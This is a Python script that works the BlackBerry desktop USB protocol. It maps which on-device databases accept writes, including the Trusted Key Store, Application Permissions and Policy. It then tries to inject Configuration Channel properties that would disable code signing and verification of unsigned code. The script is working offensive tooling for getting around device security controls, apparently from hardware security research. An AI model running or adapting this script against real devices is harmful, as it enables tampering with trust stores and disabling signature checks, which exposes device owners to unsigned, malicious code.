#!/usr/bin/env python3 -Iu
"""Map which databases accept AddRecord.

Systematically test AddRecord on all 130 databases to find every writable one.
Then try writing security-relevant config properties to Configuration Channel.
"""
import usb.core, usb.util, struct, sys, time, os

EP_OUT = 0x02; EP_IN = 0x82
seq = [0]
def next_seq():
    s = seq[0]; seq[0] = (s + 1) & 0xFF; return s
def build_cp(op, ch=0xFF, fl=0, pl=b''):
    return struct.pack('<HH', 0, 8 + len(pl)) + struct.pack('BBBB', op, ch, fl, next_seq()) + pl
def barry_frame(sock, data):
    return struct.pack('<HH', sock, 4 + len(data)) + data

class BB:
    def __init__(self):
        self.dev = usb.core.find(idVendor=0x0FCA, idProduct=0x8004)
        if not self.dev: sys.exit('No BB device (0x8004)')
        for iface in range(2):
            try:
                if self.dev.is_kernel_driver_active(iface): self.dev.detach_kernel_driver(iface)
            except: pass
        try: self.dev.set_configuration()
        except: pass
        usb.util.claim_interface(self.dev, 0)
    def tx(self, data): self.dev.write(EP_OUT, data, timeout=5000)
    def rx(self, t=5000):
        try: return bytes(self.dev.read(EP_IN, 0x10000, timeout=t))
        except: return None
    def auto_seq(self, r):
        if r and len(r) >= 8 and r[0] == 0 and r[1] == 0 and r[4] == 0x13:
            self.tx(build_cp(0x13, r[5], pl=r[8:12] if len(r) >= 12 else b'\x00'*4))
            return True
        return False
    def drain(self, t=1000):
        while True:
            r = self.rx(t)
            if r is None: break
            self.auto_seq(r); t = 300

def negotiate_and_open_desktop(bb):
    seq[0] = 0
    bb.tx(build_cp(1, 0xFF, pl=os.urandom(8)))
    for _ in range(5):
        r = bb.rx(3000)
        if r and len(r) >= 8 and r[4] == 0x02: break
    for atype, bsize in [(1,0x14),(4,0x08),(5,0x04),(6,0x04),(7,0x04),(8,0x04),
                          (0xA,0x04),(0xB,0x04),(0xC,0x02),(2,0x7D0),(3,0x7D0),
                          (0xD,0x08),(0xF,0x0F),(0x10,0x01),(0x11,0x04)]:
        bb.tx(build_cp(5, 0xFF, pl=struct.pack('<HH', bsize, atype)))
        for _ in range(5):
            r = bb.rx(2000)
            if r is None or (len(r) >= 8 and r[4] == 6): break
    bb.tx(build_cp(0x1B, 0xFF, pl=struct.pack('<I', 1)))
    for _ in range(3): bb.rx(2000)
    usb.util.release_interface(bb.dev, 0)
    time.sleep(0.3)
    bb.dev = usb.core.find(idVendor=0x0FCA, idProduct=0x8004)
    for iface in range(2):
        try:
            if bb.dev.is_kernel_driver_active(iface): bb.dev.detach_kernel_driver(iface)
        except: pass
    usb.util.claim_interface(bb.dev, 0)
    try: usb.util.claim_interface(bb.dev, 1)
    except: pass
    seq[0] = 0
    bb.tx(build_cp(1, 0xFF, pl=os.urandom(8)))
    for _ in range(5):
        r = bb.rx(3000)
        if r and len(r) >= 8 and r[4] == 0x02: break
    for atype, bsize in [(1,0x14),(4,0x08),(5,0x04),(6,0x04),(7,0x04),(8,0x04),
                          (0xA,0x04),(0xB,0x04),(0xC,0x02),(2,0x7D0),(3,0x7D0),
                          (0xD,0x08),(0xF,0x0F),(0x10,0x01),(0x11,0x04)]:
        bb.tx(build_cp(5, 0xFF, pl=struct.pack('<HH', bsize, atype)))
        for _ in range(5):
            r = bb.rx(2000)
            if r is None or (len(r) >= 8 and r[4] == 6): break
    padded = ('RIM Desktop' + '\x00' * 5).encode('ascii')
    bb.tx(build_cp(7, 0xFF, pl=padded))
    desk_ch = None
    for _ in range(20):
        r = bb.rx(5000)
        if r is None: break
        if bb.auto_seq(r): continue
        if len(r) >= 8 and r[0] == 0 and r[1] == 0:
            if r[4] == 8: desk_ch = r[5]; break
    if desk_ch is None: sys.exit("Desktop timeout")
    bb.tx(build_cp(0x0A, desk_ch, pl=struct.pack('<I', 0x00031000)))
    for _ in range(10):
        r = bb.rx(5000)
        if r is None: break
        if bb.auto_seq(r): continue
        if len(r) >= 8 and r[4] == 0x10: break
    bb.drain(1000)
    return desk_ch

def send_next_record(bb, desk_ch):
    bb.tx(barry_frame(desk_ch, struct.pack('BBB', 0x41, 0x00, 0x00)))

def load_command_table(bb, desk_ch):
    ct_req = struct.pack('BBBBB', 0x40, 0x00, 0x01, 0x00, 0x00)
    bb.tx(barry_frame(desk_ch, ct_req))
    all_data = b''
    for _ in range(20):
        r = bb.rx(5000)
        if r is None: break
        if bb.auto_seq(r): continue
        sock = r[0] | (r[1] << 8) if len(r) >= 4 else -1
        if sock == desk_ch and len(r) > 4:
            payload = r[4:]
            if payload[0] == 0x41: break
            elif payload[0] in (0x40, 0x60):
                all_data += payload[2:]
                send_next_record(bb, desk_ch)
    pos = 0; db_cmd = 0
    while pos < len(all_data):
        if pos + 2 > len(all_data): break
        ns = all_data[pos]; code = all_data[pos+1]
        if ns == 0: pos += 2; continue
        if pos + 2 + ns > len(all_data): break
        name = all_data[pos+2:pos+2+ns].decode('ascii', errors='replace')
        if name == "Database Access": db_cmd = code
        pos += 2 + ns
    return db_cmd or 1

def get_dbdb(bb, desk_ch, table_cmd):
    req = struct.pack('BBB', 0x40, table_cmd, 0x4A)
    bb.tx(barry_frame(desk_ch, req))
    all_data = b''
    is_first = True
    for _ in range(500):
        r = bb.rx(5000)
        if r is None: break
        if bb.auto_seq(r): continue
        sock = r[0] | (r[1] << 8) if len(r) >= 4 else -1
        if sock == desk_ch and len(r) > 4:
            payload = r[4:]
            cmd = payload[0]
            if cmd == 0x41:
                break
            elif cmd in (0x40, 0x60):
                resp = payload[2:]
                if is_first:
                    all_data += resp[6:]
                    is_first = False
                else:
                    all_data += resp[2:]
                send_next_record(bb, desk_ch)
    databases = []
    pos = 0
    while pos + 16 <= len(all_data):
        db_num = struct.unpack_from('<H', all_data, pos)[0]
        db_size = struct.unpack_from('<I', all_data, pos + 3)[0]
        rec_count = struct.unpack_from('<I', all_data, pos + 7)[0]
        name_size = struct.unpack_from('<H', all_data, pos + 13)[0]
        if pos + 16 + name_size + 2 > len(all_data): break
        name = all_data[pos+16:pos+16+name_size].decode('ascii', errors='replace')
        databases.append({'id': db_num, 'name': name, 'recs': rec_count, 'size': db_size})
        pos += 16 + name_size + 2
    return databases

def try_add_record(bb, desk_ch, table_cmd, db_id, data=b''):
    uid = 0xBB99FF00 | (db_id & 0xFF)
    hdr = struct.pack('<BBB H B I B', 0x40, table_cmd, 0x41, db_id, 0, uid, 0x01)
    bb.tx(barry_frame(desk_ch, hdr + data))
    for _ in range(30):
        r = bb.rx(3000)
        if r is None: return -99
        if bb.auto_seq(r): continue
        sock = r[0] | (r[1] << 8) if len(r) >= 4 else -1
        if sock == desk_ch and len(r) > 4:
            payload = r[4:]
            if payload[0] == 0x41:
                return payload[2] if len(payload) > 2 else -1
    return -99

def delete_record(bb, desk_ch, table_cmd, db_id, index):
    req = struct.pack('<BBB H', 0x40, table_cmd, 0x52, db_id) + struct.pack('>H', index)
    bb.tx(barry_frame(desk_ch, req))
    for _ in range(30):
        r = bb.rx(5000)
        if r is None: return -1
        if bb.auto_seq(r): continue
        sock = r[0] | (r[1] << 8) if len(r) >= 4 else -1
        if sock == desk_ch and len(r) > 4:
            if r[4:][0] == 0x41:
                return r[4:][2] if len(r[4:]) > 2 else -1
    return -1

def get_rst(bb, desk_ch, table_cmd, db_id):
    req = struct.pack('<BBB H', 0x40, table_cmd, 0x53, db_id)
    bb.tx(barry_frame(desk_ch, req))
    all_entries = b''
    for _ in range(500):
        r = bb.rx(5000)
        if r is None: break
        if bb.auto_seq(r): continue
        sock = r[0] | (r[1] << 8) if len(r) >= 4 else -1
        if sock == desk_ch and len(r) > 4:
            payload = r[4:]
            cmd = payload[0]
            if cmd == 0x41: break
            elif cmd in (0x40, 0x60):
                resp = payload[2:]
                if len(resp) > 6: all_entries += resp[6:]
                send_next_record(bb, desk_ch)
    records = []
    pos = 0
    while pos + 12 <= len(all_entries):
        rtype = all_entries[pos]
        idx = struct.unpack_from('>H', all_entries, pos + 1)[0]
        uid = struct.unpack_from('>I', all_entries, pos + 3)[0]
        records.append({'index': idx, 'type': rtype, 'uid': uid})
        pos += 12
    return records

def make_field(ftype, data):
    return struct.pack('<H', len(data)) + bytes([ftype]) + data


def main():
    print("Database Write Map", flush=True)
    print("=" * 60, flush=True)

    bb = BB()
    desk_ch = negotiate_and_open_desktop(bb)
    table_cmd = load_command_table(bb, desk_ch)
    print("Desktop ch=%d, tableCmd=0x%02x" % (desk_ch, table_cmd), flush=True)

    # Get all databases
    databases = get_dbdb(bb, desk_ch, table_cmd)
    print("%d databases found\n" % len(databases), flush=True)

    # Already tested: TKS(0x7d)=OK, AppPerms(0x07)=OK, Policy(0x59)=OK,
    #                 HA(0x34)=19, CSD(0x1d)=19
    already_tested = {0x7d, 0x07, 0x59, 0x34, 0x1d}

    writable = []
    denied = []

    for db in databases:
        if db['id'] in already_tested:
            continue

        rc = try_add_record(bb, desk_ch, table_cmd, db['id'])
        status = "OK" if rc == 0 else "rc=%d" % rc

        if rc == 0:
            writable.append(db)
            # Clean up - find and delete the test record
            recs = get_rst(bb, desk_ch, table_cmd, db['id'])
            for rec in recs:
                test_uid = 0xBB99FF00 | (db['id'] & 0xFF)
                if rec['uid'] == test_uid:
                    delete_record(bb, desk_ch, table_cmd, db['id'], rec['index'])
                    break
        else:
            denied.append((db, rc))

        print("  0x%04x %-35s recs=%3d  %s" % (db['id'], db['name'][:35], db['recs'], status), flush=True)

    print("\n" + "=" * 60, flush=True)
    print("WRITABLE databases (AddRecord rc=0):", flush=True)
    for db in writable:
        print("  0x%04x %s (%d records)" % (db['id'], db['name'], db['recs']), flush=True)

    # Also list from known tests
    print("  0x007d Trusted Key Store (known OK)", flush=True)
    print("  0x0007 Application Permissions (known OK)", flush=True)
    print("  0x0059 Policy (known OK)", flush=True)

    print("\nDENIED databases:", flush=True)
    rc_counts = {}
    for db, rc in denied:
        rc_counts[rc] = rc_counts.get(rc, 0) + 1
    for rc, count in sorted(rc_counts.items()):
        print("  rc=%d: %d databases" % (rc, count), flush=True)

    # ================================================================
    # Phase 2: If Config Channel is writable, inject security properties
    # ================================================================
    CONFIG_DB = 0x20
    is_writable = any(db['id'] == CONFIG_DB for db in writable)

    if is_writable:
        print("\n=== Config Channel is WRITABLE! ===", flush=True)
        # Try adding security-related Java properties
        # Format from existing records: type=0x7f[02], type=0x01[value], type=0x02[int],
        #   type=0x03[04 + padding], type=0x40[size], type=0x05[property_name]

        security_props = [
            ("net.rim.device.security.codesigning.enabled", 0),
            ("net.rim.device.api.system.RuntimeStore.allowUnsigned", 1),
            ("net.rim.security.verifycodsignatures", 0),
        ]

        for prop_name, prop_val in security_props:
            # Build a config record matching the format of existing ones
            rec_data = b''
            rec_data += make_field(0x7f, b'\x02')
            rec_data += make_field(0x01, struct.pack('<I', prop_val))
            rec_data += make_field(0x02, struct.pack('<I', prop_val))
            rec_data += make_field(0x03, struct.pack('<I', 0x04) + b'\x00' * 4)
            rec_data += make_field(0x40, struct.pack('<H', len(prop_name)))
            rec_data += make_field(0x05, (prop_name + '\x00').encode('ascii'))

            uid = 0xBB990400 + hash(prop_name) % 0xFF
            hdr = struct.pack('<BBB H B I B', 0x40, table_cmd, 0x41, CONFIG_DB, 1, uid, 0x01)
            bb.tx(barry_frame(desk_ch, hdr + rec_data))
            rc = -99
            for _ in range(30):
                r = bb.rx(5000)
                if r is None: break
                if bb.auto_seq(r): continue
                sock = r[0] | (r[1] << 8) if len(r) >= 4 else -1
                if sock == desk_ch and len(r) > 4:
                    payload = r[4:]
                    if payload[0] == 0x41:
                        rc = payload[2] if len(payload) > 2 else -1
                        break
            print("  '%s'=%d: rc=%d" % (prop_name, prop_val, rc), flush=True)
            if rc == 0:
                # Clean up
                recs = get_rst(bb, desk_ch, table_cmd, CONFIG_DB)
                for rec in recs:
                    if rec['uid'] == uid:
                        delete_record(bb, desk_ch, table_cmd, CONFIG_DB, rec['index'])
                        break

    bb.drain(1000)
    print("\nDone", flush=True)


if __name__ == '__main__':
    main()
